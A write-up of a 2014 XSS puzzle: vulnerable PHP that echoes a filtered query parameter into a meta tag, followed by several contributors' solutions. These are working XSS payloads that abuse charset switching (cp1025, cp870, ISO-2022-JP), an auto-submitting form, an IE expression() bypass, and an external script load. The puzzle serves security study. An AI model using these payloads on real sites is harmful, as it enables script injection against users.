# kcal.pw Puzzle 1
XSS Puzzle published in August 2014

## Code

```
<!--
<?php header('X-Frame-Options: deny'); ?>
<!doctype html>
<html lang='en'>
<head>
    <meta http-equiv='Content-Type' content='text/html;charset=utf-8'>
    <meta name='description' content='This is about <?php echo htmlspecialchars(str_replace('+', '', $_GET['xss'])); ?>'>
    <title>XSS Puzzle</title>
</head>
<body>
...
</body>
</html>
```

## Solutions

@kinugawamasato [PoC](http://tinyurl.com/mrvpdb9)

```
;charset=cp1025'http-equiv='Content-Type' LÉÙÔ@É~[@ÖÔä¢Ö¥Å~m~`JZ^NNm^mm~mNm^mmmm~mmNmm^mmmmmm~mmmmNmm^[JMOO}}N}}]
JmZNMOO}}N}}]JmmZNMOO}}N}}]JmmmmZNMO}}N}}]JmZNM[N}}]JmmmmmmZZMm]n&
<meta http-equiv=>
```

@orenhafif [PoC](http://jsbin.com/rixid/1)

```
<body onload="document.forms(0).submit()"  >
<form method="post" action="http://kcal.pw/puzzle.php?xss=;charset=cp870'+http-equiv='content-type'nL%E2%A5%87%40%D6%95%2b%D4%96%E4%A2%85%D6%A5%C5%99~m~NO%7F%7F%5Emm~mNm%5Emmm~mmNmm%5Emmmm~mmmNm%5Emmmmm~mmmmNmm%5Emmmmmm~
mmmmmNm%5E%5B~%7F%E3%83%96%E3%95%A2%E3%99%A4%7F%5E%5B%5B~%7F%E3%A3%96%E3%99%81%E3%93%85%7F%5E%5BJmZN%5BJmmZN%5BJmmmZN%5BJmmmmZ%5E%5B%5B%5B~%5BJmZN%5BJmmZN%5BJmmmZN%5BJmmmmZN%5B%5BJmZN%5BJmmmmmZN%5BJmmmmmmZN%5BJmZN%5B%5BJmZN%5BJmmZN%5BJmmmmm
Z%5E%5B%5B%5B%5B~%5B%5BJmmmmZN%5B%5BJmmmmmZN%5B%5BJmmmmmmZN%5BJmmmmm
ZN%5B%5BJmZ%5EJZJ%5B%5B%5BZJ%5B%5B%5BZM%5B%5B%5B%5BN%7FM%7FNmN%7F%5D%7F%5DM%5Dn">
<input name="<meta+http-equiv='Content-Type' " value="" />
</form>
```

Orenhafif's second bypass with expressions in IE 10 by using the iE7 emulate mode, It would also work with IE11 in Intranet zone only. 

```

<meta content='ThisIsAbout=EmulateIE7' http-equiv='x-ua-compatible' style='width:expression(alert(1))' > 

```
@0x6D6172696F & @rafaybaloch [PoC](http://tinyurl.com/kptymx9)

```
<meta/http-equiv='charset=ISO-2022-JP$+B(+B$+B(+Bsvg/o+nload='alert(1)
```

@insertScript [PoC](http://tinyurl.com/ms7k64j)

```
 'charset=ISO-2022-JP bla='<meta http-equiv=' $+B(+B$+B(+B
script src=//html5sec.org/test.js $+B(+B$+B(+B/script $+B(+B
```

## Background Info